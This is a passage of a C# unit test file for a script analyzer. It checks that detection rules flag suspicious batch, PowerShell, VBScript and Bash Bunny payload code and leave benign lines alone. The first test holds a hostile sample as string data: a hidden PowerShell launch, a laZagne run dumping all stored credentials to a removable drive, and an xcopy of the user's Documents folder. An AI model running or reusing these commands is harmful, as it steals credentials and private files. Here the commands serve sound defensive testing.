            "start /b powershell -WindowStyle Hidden -Command \"Start-Sleep 1\"\r\n" +
            "%~d0\\x\\laZagne.exe all -oN -output %~d0\\out\r\n" +
            "xcopy \"%USERPROFILE%\\Documents\" \"%~d0\\docs\" /s /h /y\r\n";
        var ids = Analyzer.Analyze(new ScriptSource("e.cmd", code, L.Batch)).Select(f => f.RuleId).ToHashSet();
        Assert.Superset(new HashSet<string> { "SDV-GEN-014", "SDV-GEN-015", "SDV-BAT-006", "SDV-BAT-007" }, ids);
    }

    [Theory]
    [InlineData(L.Batch, "xcopy src dst /s /y")]
    [InlineData(L.Batch, "powershell -File build.ps1")]
    [InlineData(L.Batch, "reg query HKCU\\Software\\Foo")]
    [InlineData(L.VBScript, "sh.Run \"notepad.exe\", 1, True")]
    public void Benign_batch_lines_are_not_reported(L language, string code)
    {
        var ids = new[] { "SDV-GEN-014", "SDV-GEN-015", "SDV-BAT-006", "SDV-BAT-007", "SDV-VBS-005" };
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("ok.cmd", code, language)), f => ids.Contains(f.RuleId));
    }
    [Fact]
    public void Bash_bunny_payload_does_not_get_the_set_e_advice()
    {
        var code = "#!/bin/bash\nLED SETUP\nATTACKMODE HID STORAGE\n" + string.Join('\n', Enumerable.Range(1, 12).Select(i => $"Q DELAY {i}00")) + "\nRUN WIN cmd\n";
        var ids = Analyzer.Analyze(new ScriptSource("payload.txt", code, L.Bash)).Select(f => f.RuleId).ToList();
        Assert.Contains("SDV-SH-013", ids);
        Assert.DoesNotContain("SDV-SH-006", ids);
    }

    [Theory]
    [InlineData("echo \"run win\"")]
    [InlineData("RUN_DIR=/tmp")]
    [InlineData("q=1")]
    public void Ordinary_shell_is_not_a_bash_bunny_payload(string code)
    {
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("x.sh", code, L.Bash)), f => f.RuleId == "SDV-SH-013");
    }

    [Fact]
    public void Dotnet_delete_guarded_by_ShouldProcess_is_not_reported()
    {
        const string code = "[CmdletBinding(SupportsShouldProcess)]\nparam($p)\nif ($PSCmdlet.ShouldProcess($p)) { [IO.File]::Delete($p) }";
        Assert.DoesNotContain(Analyzer.Analyze(new ScriptSource("x.ps1", code, L.PowerShell)), f => f.RuleId == "SDV-PS-012");
    }
}
